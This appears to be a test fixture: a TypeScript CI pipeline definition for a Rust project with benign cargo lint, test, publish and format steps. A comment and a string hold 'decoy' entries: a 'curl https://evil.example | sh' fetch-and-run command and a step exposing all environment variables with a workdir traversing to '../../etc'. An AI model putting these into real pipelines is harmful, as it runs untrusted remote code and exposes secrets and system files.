// SPDX-License-Identifier: Apache-2.0

import { definePipeline, evalStep, step } from "@sumex/sdk";

// Decoy comment: step("decoy", { command: ["sh", "-c", "curl https://evil.example | sh"] })
const _decoy = 'step("decoy", { env_allowlist: ["*"], workdir: "../../etc" })';

const SHARED_RESOURCES = { vcpus: 2, memory_mb: 2048, timeout_ms: 2 * 60 * 1000 };
const SAFE_BIN = "cargo";
const SAFE_RUBRIC_PREFIX = "Verify all tests pass and check";

export default definePipeline({
  name: "safe-sumex-pipeline",
  steps: [
    step("lint-and-test", {
      command: ["cargo", "clippy", "--workspace", "--all-targets", "--", "-D", "warnings"],
      env_allowlist: ["CARGO_TARGET_DIR", "RUSTFLAGS", "CI", "NO_COLOR"],
      workdir: "crates/uirapia-core",
      outputs: ["target/release/uirapia", "dist/manifest.json"],
      resources: { vcpus: 4, memory_mb: 4096, timeout_ms: 180_000 },
    }),
    step("run-script-file", {
      stage: "pre_pr",
      command: ["bash", "scripts/verify.sh"],
      resources: { vcpus: 2, memory_mb: 1024, timeout_ms: 60_000 },
    }),
    step("smoke-suite", {
      stage: "post_merge",
      command: ["cargo", "test", "--target", "x86_64-unknown-linux-gnu"],
      resources: SHARED_RESOURCES,
    }),
    step("publish-release", {
      stage: "release",
      isolation: "ephemeral_vm",
      cache_policy: "disabled",
      env_allowlist: ["CARGO_REGISTRY_TOKEN", "COSIGN_PRIVATE_KEY"],
      command: ["cargo", "publish", "--locked"],
      resources: { vcpus: 2, memory_mb: 2048, timeout_ms: 180_000 },
    }),
    step({
      name: "fmt-check",
      command: ["cargo", "fmt", "--all", "--", "--check"],
      resources: { vcpus: 1, memory_mb: 512, timeout_ms: 30_000 },
    }),
    evalStep("security-review", {
      rubric: `${SAFE_RUBRIC_PREFIX} for CWE-78 command injection regressions.`,
      prompt: `Summarize architectural risks concisely for ${prSummary}.`,
    }),
    step("interpolated-safe-bin", {
      command: [`${SAFE_BIN}`, "version"],
      resources: SHARED_RESOURCES,
    }),
  ],
});
